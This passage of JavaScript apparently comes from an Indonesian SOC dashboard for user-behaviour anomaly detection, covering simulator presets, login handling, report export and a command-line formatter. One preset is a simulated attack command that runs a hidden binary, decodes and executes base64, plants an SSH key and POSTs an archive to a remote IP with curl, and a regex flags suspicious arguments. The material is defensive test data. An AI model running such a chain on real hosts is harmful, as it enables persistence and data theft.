    features: {
      total_events: 22, ssh_logon_count: 1, sudo_exec_count: 0, failed_auth_count: 5,
      off_hours_events: 22, is_weekend: 0, avg_hour: 1.25, unique_commands: 6,
      command_diversity: 0.2727, unique_targets: 4, shell_recon_count: 3,
      sensitive_file_access_count: 0, archive_transfer_count: 0, admin_cmd_ratio: 0.1364,
      unseen_source_ip_count: 1, persistence_or_account_mod_count: 0,
      exec_from_temp_or_obfuscated_count: 0, unseen_command_count: 3
    }
  },
  scen_d: {
    user_id: "sim_lin_u03",
    profile_baseline: "Linux_Standard_User",
    cmdline: "/dev/shm/.kworker_sync | echo aWQ7IHVuYW1lIC1h | base64 -d | sh | crontab -l | echo '# sync-key-temp' >> ~/.ssh/authorized_keys | tar -czf /tmp/.cache_sync.tar.gz /etc/hosts | curl -s -X POST -F file=@/tmp/.cache_sync.tar.gz http://100.64.0.99:8888/sync",
    rules: ["80790", "80791"],
    features: {
      total_events: 24, ssh_logon_count: 1, sudo_exec_count: 0, failed_auth_count: 0,
      off_hours_events: 24, is_weekend: 0, avg_hour: 23.1, unique_commands: 9,
      command_diversity: 0.375, unique_targets: 6, shell_recon_count: 1,
      sensitive_file_access_count: 0, archive_transfer_count: 2, admin_cmd_ratio: 0.0417,
      unseen_source_ip_count: 0, persistence_or_account_mod_count: 2,
      exec_from_temp_or_obfuscated_count: 2, unseen_command_count: 5
    }
  }
};

const SCHEMA_SIM_CONFIG = {
  windows_v25_16f: {
    osType: "windows",
    featureSchema: "v2.5_16f",
    heading: "Vektor 16 Fitur Perilaku · Windows v2.5 (Rasio dihitung otomatis)",
    defaultUser: "user_02",
    adminUsers: ["user_03"],
    profiles: [
      { value: "General_Staff", label: "General_Staff" },
      { value: "Privileged_Staff", label: "Privileged_Staff" }
    ],
    meta: FEATURE_META,
    baselines: USER_BASELINES,
    presets: PRESETS,
    ratioInputs: ["total_events", "unique_processes", "admin_action_count", "doc_action_count"]
  },
  windows_v3_18f: {
    osType: "windows",
    featureSchema: "v3.0_18f",
    heading: "Vektor 18 Fitur Perilaku · Windows v3.0 Opsi W-1 (Rasio dihitung otomatis)",
    defaultUser: "sim_win_u02",
    adminUsers: ["sim_win_u03"],
    profiles: [
      { value: "General_Staff", label: "General_Staff" },
      { value: "Privileged_Staff", label: "Privileged_Staff" }
    ],
    meta: WINDOWS_V3_18F_META,
    baselines: WIN_V3_BASELINES,
    presets: WIN_V3_PRESETS,
    ratioInputs: ["total_events", "unique_processes", "recon_or_admin_cmd_count"]
  },
  linux_18f: {
    osType: "linux",
    featureSchema: "v3.0_18f",
    heading: "Vektor 18 Fitur Perilaku · Linux v3.0 Opsi W-1 (Rasio dihitung otomatis)",
    defaultUser: "sim_lin_u01",
    adminUsers: ["sim_lin_u02"],
    profiles: [
      { value: "Linux_Standard_User", label: "Linux_Standard_User" },
      { value: "Linux_Sudoer_Admin", label: "Linux_Sudoer_Admin" }
    ],
    meta: LINUX_18F_META,
    baselines: LINUX_18F_BASELINES,
    presets: LINUX_18F_PRESETS,
    ratioInputs: ["total_events", "unique_commands", "sudo_exec_count", "shell_recon_count"]
  }
};

const VIEW_LABELS = {
  dashboard: "Dashboard",
  fleet: "Armada Agent",
  events: "Riwayat Event",
  simulator: "Simulator Payload",
  benchmark: "Benchmark Model",
  settings: "Pengaturan Sistem",
  apikeys: "Manajemen API Key",
  resources: "Monitor Resource VM"
};

const VIEW_META = {
  dashboard: {
    heading: "Ringkasan Keamanan",
    subtitle: "Pemantauan skor risiko entitas, evolusi anomali, dan insiden terkini berbasis Hybrid Ensemble.",
    showFilterBar: true
  },
  fleet: {
    heading: "Armada Multi-Agent",
    subtitle: "Pilih kartu VM di bawah untuk memeriksa daftar pengguna, kematangan baseline, dan riwayat evaluasinya.",
    showFilterBar: false
  },
  events: {
    heading: "Riwayat & Verifikasi Event",
    subtitle: "Telusuri seluruh evaluasi jendela, saring tingkat risiko, dan lakukan verifikasi analis (triage).",
    showFilterBar: true
  },
  simulator: {
    heading: "Simulator Payload UEBA",
    subtitle: "Uji respons Isolation Forest, XGBoost, dan Hybrid 5-Gate secara interaktif terhadap baseline pengguna.",
    showFilterBar: false
  },
  benchmark: {
    heading: "Benchmark & Evaluasi Model",
    subtitle: "Perbandingan kinerja pada jendela uji unseen (Linux 18F & Windows 18F) serta simulasi sensitivitas ambang batas.",
    showFilterBar: false
  },
  settings: {
    heading: "Pengaturan Sistem & Kebijakan",
    subtitle: "Kelola aturan deteksi operasional (hot-reload), konektivitas Wazuh non-secret, dan preferensi dashboard.",
    showFilterBar: false
  },
  apikeys: {
    heading: "Manajemen API Key Aman",
    subtitle: "Kebijakan Zero-Plaintext untuk secret lingkungan (.env) dan Service API Key internal least-privilege.",
    showFilterBar: false
  },
  resources: {
    heading: "Monitor Transparansi Resource VM",
    subtitle: "Observability Day-2 terpadu: metrik backend psutil, Syscollector Wazuh (:55000), dan heartbeat host 60 detik.",
    showFilterBar: false
  }
};

const SEVERITY_ORDER = ["NORMAL", "NOTICE", "WARNING", "CRITICAL"];

let timelineChartInstance = null;
let severityChartInstance = null;
let comparisonChartInstance = null;
let baselineChartInstance = null;
let resourceTrendChartInstance = null;

let currentTimelineItems = [];
let currentDbCountsSummary = [];
let currentTotalDbRecords = 0;
let currentUsersProfiles = [];
let currentRecentAlerts = [];
let currentFleetAgents = [];
let selectedFleetAgentId = null;
let selectedDeepDiveUser = null;
let selectedEvalItem = null;
let selectedEvalId = null;
let activeModelFilter = "all";
let pollTimer = null;
let benchmarkLoaded = false;
let cachedComparisonOverall = null;
let perWindowTestPredictions = [];
let activeBenchmarkOs = "linux";
let cachedBenchmarkData = null;
let activeTriageQuickFilter = "ALL";
let fleetSyncInFlight = false;
let lastWazuhLiveSyncAt = 0;
let liveSyncIntervalMs = 30000;
let runtimeUiPrefs = {
  auto_refresh_ms: 15000,
  live_sync_interval_ms: 30000,
  show_seed_events: false
};

function resolveTriageStatus(item) {
  if (!item) return "AUTO_CLEARED";
  const sev = String(item.severity_level || "NORMAL").toUpperCase();
  const score = Number(item.ensemble_risk_score ?? item.ensemble_score ?? 0);
  const isNonNormal = sev !== "NORMAL" || score >= 65.0;
  const raw = String(item.triage_status || item.alert_triage_status || "").toUpperCase();

  if (raw === "CONFIRMED_TRUE" || raw === "CONFIRMED_COMPROMISE") return "CONFIRMED_TRUE";
  if (raw === "INVESTIGATING") return "INVESTIGATING";
  if (raw === "FALSE_POSITIVE") return "FALSE_POSITIVE";
  if (raw === "BENIGN_ANOMALY") return "BENIGN_ANOMALY";
  if (raw === "UNREVIEWED" || raw === "OPEN") return "UNREVIEWED";

  // Spesifikasi 5.1: Hanya kategori NORMAL (< 65.0) yang boleh berstatus AUTO_CLEARED.
  // Kategori NOTICE, WARNING, dan CRITICAL (>= 65.0) wajib berstatus bawaan UNREVIEWED (Belum Diperiksa).
  return isNonNormal ? "UNREVIEWED" : "AUTO_CLEARED";
}

function triageBadgeInfo(statusOrItem, maybeItem = null) {
  const item = (statusOrItem && typeof statusOrItem === "object") ? statusOrItem : maybeItem;
  const st = item ? resolveTriageStatus(item) : String(statusOrItem || "AUTO_CLEARED").toUpperCase();
  if (st === "CONFIRMED_TRUE" || st === "CONFIRMED_COMPROMISE") {
    return { code: "CONFIRMED_TRUE", label: "TERBUKTI BENAR", cls: "sev sev-critical" };
  }
  if (st === "INVESTIGATING") {
    return { code: "INVESTIGATING", label: "DALAM INVESTIGASI", cls: "sev sev-warning" };
  }
  if (st === "UNREVIEWED" || st === "OPEN") {
    return { code: "UNREVIEWED", label: "BELUM DIPERIKSA", cls: "sev sev-notice" };
  }
  if (st === "FALSE_POSITIVE") {
    return { code: "FALSE_POSITIVE", label: "FALSE POSITIVE", cls: "sev border-slate-200 text-slate-600 bg-slate-100" };
  }
  if (st === "BENIGN_ANOMALY") {
    return { code: "BENIGN_ANOMALY", label: "ANOMALI DIKECUALIKAN", cls: "sev border-blue-200 text-blue-700 bg-blue-50" };
  }
  return { code: "AUTO_CLEARED", label: "LOLOS OTOMATIS", cls: "sev sev-normal" };
}

let socJwtToken = sessionStorage.getItem("ueba_soc_jwt") || "";
let socCurrentUser = null;

function getAuthToken() {
  return (socJwtToken || sessionStorage.getItem("ueba_soc_jwt") || "").trim();
}

function authHeaders(extra = {}) {
  const headers = { ...extra };
  const tok = getAuthToken();
  if (tok) {
    headers["Authorization"] = `Bearer ${tok}`;
  }
  return headers;
}

function showSocLoginOverlay(errMsg = "") {
  if (pollTimer) {
    clearInterval(pollTimer);
    pollTimer = null;
  }
  const ov = document.getElementById("soc-auth-overlay");
  if (ov) ov.classList.remove("hidden");
  const bar = document.getElementById("auth-session-bar");
  if (bar) bar.classList.add("hidden");
  const mobLogout = document.getElementById("btn-logout-mobile");
  if (mobLogout) mobLogout.classList.add("hidden");
  const errEl = document.getElementById("soc-login-error");
  if (errEl) {
    if (errMsg) {
      errEl.textContent = errMsg;
      errEl.classList.remove("hidden");
    } else {
      errEl.classList.add("hidden");
    }
  }
}

function isSuperAdmin() {
  return String(socCurrentUser?.role || "").toLowerCase() === "super_admin";
}

function applyRoleBasedUiAccess() {
  const admin = isSuperAdmin();
  ["settings", "apikeys"].forEach(view => {
    document.querySelectorAll(`.nav-link[data-view="${view}"]`).forEach(btn => {
      btn.classList.toggle("hidden", !admin);
    });
  });
  const resetBtn = document.getElementById("btn-reset-db");
  if (resetBtn) {
    resetBtn.classList.toggle("hidden", !admin);
  }
  const delBtn = document.getElementById("btn-open-delete-agent");
  if (delBtn && !admin) {
    delBtn.classList.add("hidden");
  }
  const userActionTh = document.getElementById("th-agent-users-action");
  if (userActionTh) {
    userActionTh.classList.toggle("hidden", !admin);
  }
  const fleetExpBtn = document.getElementById("btn-fleet-export-ml");
  if (fleetExpBtn) {
    fleetExpBtn.classList.toggle("hidden", !admin);
  }
  const benchExportCard = document.getElementById("bench-colab-export-card");
  if (benchExportCard) {
    benchExportCard.classList.toggle("hidden", !admin);
  }
  const scopeSel = document.getElementById("al-rule-scope");
  if (scopeSel) {
    const optProf = scopeSel.querySelector('option[value="profile_policy"]');
    if (optProf) optProf.disabled = !admin;
    if (!admin && scopeSel.value === "profile_policy") scopeSel.value = "entity_only";
  }
  const ttlSel = document.getElementById("al-ttl-days");
  if (ttlSel) {
    ttlSel.querySelectorAll("option").forEach(opt => {
      if (Number(opt.value) > 30) opt.disabled = !admin;
    });
    if (!admin && Number(ttlSel.value) > 30) ttlSel.value = "30";
  }
}

function hideSocLoginOverlay(userObj) {
  socCurrentUser = userObj || socCurrentUser;
  const ov = document.getElementById("soc-auth-overlay");
  if (ov) ov.classList.add("hidden");
  const bar = document.getElementById("auth-session-bar");
  const mobLogout = document.getElementById("btn-logout-mobile");
  const pill = document.getElementById("auth-user-pill");
  const avatar = document.getElementById("auth-avatar");
  if (bar) bar.classList.remove("hidden");
  if (mobLogout) mobLogout.classList.remove("hidden");
  if (pill && socCurrentUser) {
    pill.textContent = `${socCurrentUser.username} · ${socCurrentUser.role}`;
  }
  if (avatar && socCurrentUser) {
    avatar.textContent = String(socCurrentUser.username || "SA").slice(0, 2).toUpperCase();
    avatar.title = `${socCurrentUser.display_name || socCurrentUser.username} (${socCurrentUser.role})`;
  }
  applyRoleBasedUiAccess();
}

async function apiFetch(url, options = {}) {
  const merged = {
    ...options,
    headers: authHeaders(options.headers || {})
  };
  const res = await fetch(url, merged);
  if (res.status === 401 && !url.includes("/auth/login")) {
    socJwtToken = "";
    sessionStorage.removeItem("ueba_soc_jwt");
    showSocLoginOverlay("Sesi login Anda telah berakhir atau dicabut. Silakan masuk kembali.");
  }
  return res;
}

async function restoreSocSession() {
  const tok = getAuthToken();
  if (!tok) {
    showSocLoginOverlay();
    return false;
  }
  try {
    const res = await fetch(`${API_BASE}/auth/me`, {
      headers: { Authorization: `Bearer ${tok}` }
    });
    if (!res.ok) throw new Error("Sesi tidak valid");
    const data = await res.json();
    if (!data.user || !["super_admin", "soc_analyst"].includes(data.user.role)) {
      throw new Error("Akun ini tidak memiliki izin akses Dashboard SOC.");
    }
    hideSocLoginOverlay(data.user);
    return true;
  } catch {
    socJwtToken = "";
    sessionStorage.removeItem("ueba_soc_jwt");
    showSocLoginOverlay();
    return false;
  }
}

async function handleSocLogout() {
  const tok = getAuthToken();
  if (tok) {
    try {
      await fetch(`${API_BASE}/auth/logout`, {
        method: "POST",
        headers: { Authorization: `Bearer ${tok}` }
      });
    } catch {
      // Abaikan galat jaringan saat logout
    }
  }
  socJwtToken = "";
  socCurrentUser = null;
  sessionStorage.removeItem("ueba_soc_jwt");
  showSocLoginOverlay();
  showToast("Anda telah keluar dari sesi SOC Dashboard.", "info");
}

let selectedActivityRange = "7d";

function syncActivityReportFilters() {
  const agSel = document.getElementById("act-filter-agent");
  const uSel = document.getElementById("act-filter-user");
  if (agSel) {
    const prevAg = agSel.value || "ALL";
    const agents = new Set();
    (currentFleetAgents || []).forEach(a => {
      if (a.agent_id && a.agent_id !== "WIN-SIM-VM01") agents.add(a.agent_id);
    });
    (currentUsersProfiles || []).forEach(u => {
      const aid = u.agent_id || u.host_assigned || "";
      if (aid && aid !== "WIN-SIM-VM01") agents.add(aid);
    });
    agSel.innerHTML = `<option value="ALL">Semua Agent Nyata</option>` +
      [...agents].sort().map(a => `<option value="${escapeHtml(a)}">${escapeHtml(a)}</option>`).join("");
    if ([...agents].includes(prevAg)) agSel.value = prevAg;
  }
  if (uSel) {
    const prevU = uSel.value || "ALL";
    const agPick = agSel?.value || "ALL";
    const users = new Set();
    (currentUsersProfiles || []).forEach(u => {
      const aid = u.agent_id || u.host_assigned || "";
      if (aid === "WIN-SIM-VM01") return;
      if (agPick !== "ALL" && aid !== agPick) return;
      if (u.user_id) users.add(String(u.user_id));
    });
    uSel.innerHTML = `<option value="ALL">Semua Akun</option>` +
      [...users].sort().map(u => `<option value="${escapeHtml(u)}">${escapeHtml(u)}</option>`).join("");
    if ([...users].includes(prevU)) uSel.value = prevU;
  }
}

function setActivityRangePreset(preset) {
  selectedActivityRange = preset;
  document.querySelectorAll(".act-range-btn").forEach(btn => {
    const isSel = btn.getAttribute("data-act-range") === preset;
    btn.className = isSel
      ? "act-range-btn btn btn-sm btn-primary"
      : "act-range-btn btn btn-sm";
  });
  const customWrap = document.getElementById("act-custom-dates");
  if (customWrap) {
    customWrap.classList.toggle("hidden", preset !== "custom");
  }
}

function openActivityReportModal() {
  const modal = document.getElementById("modal-activity-report");
  if (!modal) return;
  syncActivityReportFilters();
  const todayStr = new Date().toISOString().slice(0, 10);
  const weekAgoStr = new Date(Date.now() - 6 * 86400000).toISOString().slice(0, 10);
  const fromEl = document.getElementById("act-date-from");
  const toEl = document.getElementById("act-date-to");
  if (fromEl && !fromEl.value) fromEl.value = weekAgoStr;
  if (toEl && !toEl.value) toEl.value = todayStr;
  setActivityRangePreset(selectedActivityRange || "7d");
  modal.classList.remove("hidden");
  modal.classList.add("flex");
}

function closeActivityReportModal() {
  const modal = document.getElementById("modal-activity-report");
  if (!modal) return;
  modal.classList.add("hidden");
  modal.classList.remove("flex");
}

async function downloadActivityAuditReport(format) {
  try {
    const mode = document.getElementById("act-report-mode")?.value || "summary";
    const agFilter = document.getElementById("act-filter-agent")?.value || "ALL";
    const usrFilter = document.getElementById("act-filter-user")?.value || "ALL";
    const params = new URLSearchParams({
      format,
      mode,
      range: selectedActivityRange || "7d",
      include_seed: "false",
    });
    if (selectedActivityRange === "custom") {
      const df = document.getElementById("act-date-from")?.value || "";
      const dt = document.getElementById("act-date-to")?.value || "";
      if (!df || !dt) {
        showToast("Pilih tanggal mulai dan tanggal akhir terlebih dahulu.", "warn");
        return;
      }
      params.set("date_from", df);
      params.set("date_to", dt);
    }
    if (agFilter !== "ALL") params.set("agent_id", agFilter);
    if (usrFilter !== "ALL") params.set("user_id", usrFilter);

    const res = await apiFetch(`${API_BASE}/reports/activity-export?${params.toString()}`);
    if (!res.ok) {
      let msg = `HTTP ${res.status}`;
      try {
        const j = await res.json();
        if (j?.detail) msg = j.detail;
      } catch (_) {}
      throw new Error(msg);
    }
    const blob = await res.blob();
    const url = URL.createObjectURL(blob);
    if (format === "html") {
      window.open(url, "_blank");
    } else {
      const cd = res.headers.get("Content-Disposition") || "";
      const m = cd.match(/filename="([^"]+)"/);
      const a = document.createElement("a");
      a.href = url;
      a.download = m ? m[1] : `ueba_activity_audit_${mode}.csv`;
      a.click();
    }
    setTimeout(() => URL.revokeObjectURL(url), 15000);
  } catch (e) {
    showToast(`Gagal mengunduh laporan aktivitas: ${e.message}`, "error");
  }
}

async function downloadAuthenticatedReport(format, dataset) {
  try {
    const params = new URLSearchParams({ format, dataset });
    if (dataset === "live_db") {
      params.set("include_seed", runtimeUiPrefs.show_seed_events ? "true" : "false");
      const agFilter = document.getElementById("filter-agent")?.value || "ALL";
      const usrFilter = document.getElementById("filter-user")?.value || "ALL";
      if (agFilter !== "ALL") params.set("agent_id", agFilter);
      if (usrFilter !== "ALL") params.set("user_id", usrFilter);
    }
    const res = await apiFetch(`${API_BASE}/reports/export?${params.toString()}`);
    if (!res.ok) {
      const errTxt = await res.text();
      throw new Error(`HTTP ${res.status}: ${errTxt}`);
    }
    const blob = await res.blob();
    const url = URL.createObjectURL(blob);
    if (format === "html") {
      window.open(url, "_blank");
    } else {
      const a = document.createElement("a");
      a.href = url;
      a.download = `ueba_forensic_audit_${dataset}.${format}`;
      a.click();
    }
    setTimeout(() => URL.revokeObjectURL(url), 15000);
  } catch (e) {
    showToast(`Gagal mengunduh laporan audit: ${e.message}`, "error");
  }
}

// Cache signature untuk mencegah redraw grafik saat polling tidak membawa perubahan
let lastTimelineSig = "";
let lastSeveritySig = "";

function sevBadgeClass(statusOrSev) {
  const v = String(statusOrSev || "").toUpperCase();
  if (v === "CRITICAL" || v.includes("COMPROMISED")) return "sev sev-critical";
  if (v === "WARNING" || v === "INVESTIGATING") return "sev sev-warning";
  if (v === "NOTICE") return "sev sev-notice";
  return "sev sev-normal";
}

function escapeHtml(str) {
  return String(str ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

// ============================================================================
// PEMFORMAT PERINTAH TERMINAL FORENSIK (RAPI & AMAN UNTUK WINDOWS/LINUX)
// ============================================================================
let activeFlyoutCommands = [];
let flyoutCmdRawMode = false;
let flyoutCmdExpandAll = false;

function cleanEscapedCliText(rawCmd) {
  const raw = String(rawCmd ?? "").trim();
  if (!raw) return "";
  let out = raw;
  if (out.includes('\\"') || out.includes("\\\\")) {
    out = out.replace(/\\"/g, '"').replace(/\\\\/g, "\\");
  }
  return out.replace(/\s{2,}/g, " ").trim();
}

function tokenizeCliLine(cmdText) {
  const tokens = [];
  let src = String(cmdText ?? "").trim();
  if (!src) return tokens;
  // Tangani path biner Windows berspasi yang tidak berkutip (mis. C:\Program Files (x86)\...\msedge.exe --flag)
  if (!src.startsWith('"')) {
    const winHead = src.match(/^([A-Za-z]:\\.+?\.(?:exe|bat|ps1|cmd|com|msi|vbs|hta))(?=\s|$)/i);
    if (winHead) {
      tokens.push(winHead[1]);
      src = src.slice(winHead[1].length).trim();
    }
  }
  let cur = "";
  let inQuotes = false;
  for (let i = 0; i < src.length; i++) {
    const ch = src[i];
    if (ch === '"') {
      inQuotes = !inQuotes;
      cur += ch;
    } else if (/\s/.test(ch) && !inQuotes) {
      if (cur) {
        tokens.push(cur);
        cur = "";
      }
    } else {
      cur += ch;
    }
  }
  if (cur) tokens.push(cur);
  return tokens;
}

function extractBinaryAndDir(exeToken) {
  const unquoted = String(exeToken || "").replace(/^"+|"+$/g, "").trim();
  if (!unquoted) return { binName: "", dirPath: "" };
  const slashIdx = Math.max(unquoted.lastIndexOf("\\"), unquoted.lastIndexOf("/"));
  if (slashIdx === -1) return { binName: unquoted, dirPath: "" };
  return {
    binName: unquoted.slice(slashIdx + 1) || unquoted,
    dirPath: unquoted.slice(0, slashIdx),
  };
}

function shortenPathHint(dirPath) {
  const raw = String(dirPath || "").trim();
  if (!raw) return "";
  if (raw.length <= 36) return raw;
  const sep = raw.includes("\\") ? "\\" : "/";
  const parts = raw.split(sep).filter(Boolean);
  if (parts.length <= 3) return raw;
  const first = raw.startsWith("/") ? `${sep}${parts[0]}` : parts[0];
  return `${first}${sep}...${sep}${parts[parts.length - 1]}`;
}

function groupCliArguments(argTokens) {
  const lines = [];
  let i = 0;
  while (i < argTokens.length) {
    const tok = argTokens[i];
    const next = i + 1 < argTokens.length ? argTokens[i + 1] : null;
    const isShortFlagPair =
      next !== null &&
      (/^[/-][A-Za-z0-9?]{1,12}$/.test(tok) && !tok.includes("=")) &&
      !/^(?:-|--|\/[A-Za-z?]+$)/.test(next);
    if (isShortFlagPair) {
      lines.push(`${tok} ${next}`);
      i += 2;
      continue;
    }
    lines.push(tok);
    i += 1;
  }
  return lines;
}

function formatForensicCommandEntry(rawCmd) {
  const cleaned = cleanEscapedCliText(rawCmd);
  if (!cleaned) {
    return {
      badge: "CMD",
      tone: "normal",
      dirHint: "",
      fullDir: "",
      compactText: "-",
      expandedLines: ["-"],
      isLong: false,
      rawText: String(rawCmd ?? ""),
      cleanText: "",
    };
  }

  const lineageMatch = cleaned.match(/^Sysmon EID 1 Suspicious Lineage\s+([^:]+):\s*(.*)$/i);
  if (lineageMatch) {
    const pairLabel = lineageMatch[1].trim();
    const restCmd = lineageMatch[2].trim();
    const tokens = tokenizeCliLine(restCmd);
    const lines = tokens.length > 1 ? [`${pairLabel}: ${tokens[0]}`, ...groupCliArguments(tokens.slice(1)).map(a => `  ${a}`)] : [cleaned];
    return {
      badge: "LINEAGE",
      tone: "danger",
      dirHint: pairLabel,
      fullDir: pairLabel,
      compactText: `${pairLabel} — ${restCmd || cleaned}`,
      expandedLines: lines,
      isLong: cleaned.length > 110 || tokens.length >= 4,
      rawText: String(rawCmd),
      cleanText: cleaned,
    };
  }

  const psMatch = cleaned.match(/^(?:PS|PowerShell)\s*EID\s*4104\b[:\s]*(.*)$/i);
  if (psMatch) {
    const body = (psMatch[1] || cleaned).trim();
    const tokens = tokenizeCliLine(body);
    return {
      badge: "PS 4104",
      tone: "warn",
      dirHint: "ScriptBlock",
      fullDir: "PowerShell ScriptBlock Logging (EID 4104)",
      compactText: body,
      expandedLines: tokens.length >= 6 ? groupCliArguments(tokens) : [body],
      isLong: body.length > 115,
      rawText: String(rawCmd),
      cleanText: cleaned,
    };
  }

  const eidMatch = cleaned.match(/^EID\s+(\d+)\b(?:\s*\([^)]*\))?\s*(.*)$/i);
  if (eidMatch) {
    const eid = eidMatch[1];
    const rest = (eidMatch[2] || "").trim() || cleaned;
    const badgeMap = {
      "4624": "AUTH · 4624",
      "4625": "FAIL · 4625",
      "4648": "EXPLICIT · 4648",
      "4656": "SACL · 4656",
      "4663": "SACL · 4663",
      "4672": "PRIV · 4672",
      "4698": "TASK · 4698",
      "4720": "ACCT · 4720",
      "4732": "GROUP · 4732",
      "7045": "SVC · 7045",
      "13": "REG · EID 13",
      "15": "MOTW · EID 15",
      "6416": "USB · EID 6416",
    };
    const tone = ["4625", "4656", "4663"].includes(eid)
      ? "danger"
      : ["4648", "13", "4698", "4720", "4732", "7045"].includes(eid)
        ? "warn"
        : "info";
    return {
      badge: badgeMap[eid] || `EID ${eid}`,
      tone,
      dirHint: "",
      fullDir: "",
      compactText: rest,
      expandedLines: [rest],
      isLong: rest.length > 115,
      rawText: String(rawCmd),
      cleanText: cleaned,
    };
  }

  const sshMatch = cleaned.match(/^sshd\s+(.*)$/i);
  if (sshMatch) {
    const isFail = /failed|invalid/i.test(cleaned);
    return {
      badge: "SSHD",
      tone: isFail ? "danger" : "info",
      dirHint: "",
      fullDir: "",
      compactText: sshMatch[1] || cleaned,
      expandedLines: [sshMatch[1] || cleaned],
      isLong: false,
      rawText: String(rawCmd),
      cleanText: cleaned,
    };
  }

  const tokens = tokenizeCliLine(cleaned);
  if (tokens.length === 0) {
    return {
      badge: "CMD",
      tone: "normal",
      dirHint: "",
      fullDir: "",
      compactText: cleaned,
      expandedLines: [cleaned],
      isLong: false,
      rawText: String(rawCmd),
      cleanText: cleaned,
    };
  }

  const { binName, dirPath } = extractBinaryAndDir(tokens[0]);
  const lowerClean = cleaned.toLowerCase();
  const hasSuspiciousArg = /(?:\s-(?:e|en|enc|encodedcommand)\b|frombase64string|downloadstring|\\restricted\\|\/etc\/shadow)/i.test(lowerClean);
  const tone = hasSuspiciousArg ? "warn" : "normal";

  const argTokens = tokens.slice(1);
  let groupedArgs = groupCliArguments(argTokens);

  // Rapikan pembungkus cmd.exe /c "..." hanya satu lapis terluar agar path ber-spasi di dalam tetap utuh
  if (binName.toLowerCase() === "cmd.exe" && argTokens.length >= 2 && /^\/[ck]$/i.test(argTokens[0])) {
    let tailText = argTokens.slice(1).join(" ").trim();
    if (tailText.startsWith('"') && tailText.endsWith('"') && tailText.length >= 2) {
      tailText = tailText.slice(1, -1).trim();
    }
    const innerTokens = tokenizeCliLine(tailText);
    if (innerTokens.length > 1) {
      groupedArgs = [argTokens[0], ...groupCliArguments(innerTokens)];
    }
  }

  const conciseBody = argTokens.length > 0 ? `${binName} ${argTokens.join(" ")}` : binName;
  const isLong = conciseBody.length > 130 || (cleaned.length > 165 && groupedArgs.length >= 5);
  let compactText = conciseBody;
  if (conciseBody.length > 130) {
    const headRaw = conciseBody.slice(0, 74);
    const headSp = headRaw.lastIndexOf(" ");
    const headTxt = (headSp > 36 ? headRaw.slice(0, headSp) : headRaw).trim();
    if (conciseBody.length > 175) {
      const tailRaw = conciseBody.slice(-56);
      const tailSp = tailRaw.indexOf(" ");
      const tailTxt = (tailSp !== -1 && tailSp < 24 ? tailRaw.slice(tailSp + 1) : tailRaw).trim();
      compactText = tailTxt && headTxt.length + tailTxt.length + 10 < conciseBody.length
        ? `${headTxt} … ${tailTxt}`
        : `${headTxt} …`;
    } else {
      compactText = `${headTxt} …`;
    }
  }

  const expandedLines = groupedArgs.length > 0
    ? [tokens[0], ...groupedArgs.map(arg => `  ${arg}`)]
    : [tokens[0]];

  return {
    badge: binName || "CMD",
    tone,
    dirHint: shortenPathHint(dirPath),
    fullDir: dirPath,
    compactText,
    expandedLines,
    argCount: groupedArgs.length,
    isLong,
    rawText: String(rawCmd),
    cleanText: cleaned,
  };
}

function formatCommandOneLinePreview(rawCmd, maxLen = 88) {
  const cleaned = cleanEscapedCliText(rawCmd);
  if (!cleaned) return "";
  const meta = formatForensicCommandEntry(cleaned);
  const txt = meta.compactText || cleaned;
  return txt.length > maxLen ? `${txt.slice(0, maxLen - 1).trim()}…` : txt;
}

function cmdToneBadgeClass(tone) {
  if (tone === "danger") return "bg-red-50 border-red-200 text-red-700";
  if (tone === "warn") return "bg-amber-50 border-amber-200 text-amber-800";
  if (tone === "info") return "bg-emerald-50 border-emerald-200 text-emerald-700";
  return "bg-blue-50 border-blue-200 text-blue-700";
}

function renderFlyoutWebDomains(fe) {
  const wrap = document.getElementById("insp-web-domains-wrap");
  const box = document.getElementById("insp-web-domains");
  if (!wrap || !box) return;
  const doms = Array.isArray(fe?.top_web_domains)
    ? fe.top_web_domains.map(d => String(d || "").trim()).filter(Boolean)
    : [];
  if (!doms.length) {
    wrap.classList.add("hidden");
    box.innerHTML = "";
    return;
  }
  const byBr = fe?.web_domains_by_browser && typeof fe.web_domains_by_browser === "object"
    ? fe.web_domains_by_browser
    : {};
  const brForDomain = dom => {
    const hits = [];
    Object.entries(byBr).forEach(([br, list]) => {
      if (Array.isArray(list) && list.includes(dom)) hits.push(br);
    });
    return hits.length ? `Browser: ${hits.join(", ")} (DNS OS)` : "DNS OS · Domain Utama";
  };
  box.innerHTML = doms.map(d => {
    const tip = escapeHtml(brForDomain(d));
    return `<span class="mono text-[11px] px-2.5 py-1 rounded-full bg-white border border-teal-200 text-teal-800 font-medium shadow-sm" title="${tip}">${escapeHtml(d)}</span>`;
  }).join("");
  wrap.classList.remove("hidden");
}

function renderFlyoutTwoHopAttribution(fe) {
  const wrap = document.getElementById("insp-two-hop-wrap");
  const chainBox = document.getElementById("insp-two-hop-chain");
  const cmdsBox = document.getElementById("insp-two-hop-cmds");
  if (!wrap || !chainBox || !cmdsBox) return;

  const attrCmds = Array.isArray(fe?.attributed_commands) ? fe.attributed_commands : [];
  const chains = fe?.command_chains || {};
  const trees = Array.isArray(chains.process_trees) ? chains.process_trees : [];
  const tacticSeq = Array.isArray(chains.tactic_sequence) ? chains.tactic_sequence : [];
  const omitted = Number(fe?.routine_commands_omitted_count || 0);
  const winMins = Number(fe?.window_minutes || 60);
  const winLbl = winMins === 60 ? "1 jam" : `${winMins} menit`;

  if (attrCmds.length === 0 && trees.length === 0 && !chains.chain_summary) {
    wrap.classList.add("hidden");
    chainBox.innerHTML = "";
    cmdsBox.innerHTML = "";
    return;
  }

  wrap.classList.remove("hidden");
  const coordBadge = chains.is_coordinated_chain
    ? `<span class="inline-flex items-center px-2 py-0.5 rounded-full text-[10.5px] font-semibold bg-red-100 text-red-700 border border-red-200">Rantai Terkoordinasi</span>`
    : `<span class="inline-flex items-center px-2 py-0.5 rounded-full text-[10.5px] font-semibold bg-slate-100 text-slate-600 border border-slate-200">Aktivitas Terpisah / Tunggal</span>`;

  let chainHtml = `<div class="flex flex-wrap items-center justify-between gap-2">${coordBadge}<span class="text-[11px] text-slate-500">Jendela: ${escapeHtml(winLbl)}</span></div>`;
  if (chains.chain_summary) {
    chainHtml += `<div class="text-slate-800 font-medium">${escapeHtml(chains.chain_summary)}</div>`;
  }
  if (trees.length > 0) {
    chainHtml += `<div class="space-y-1 pt-1">` + trees.slice(0, 5).map(tr => {
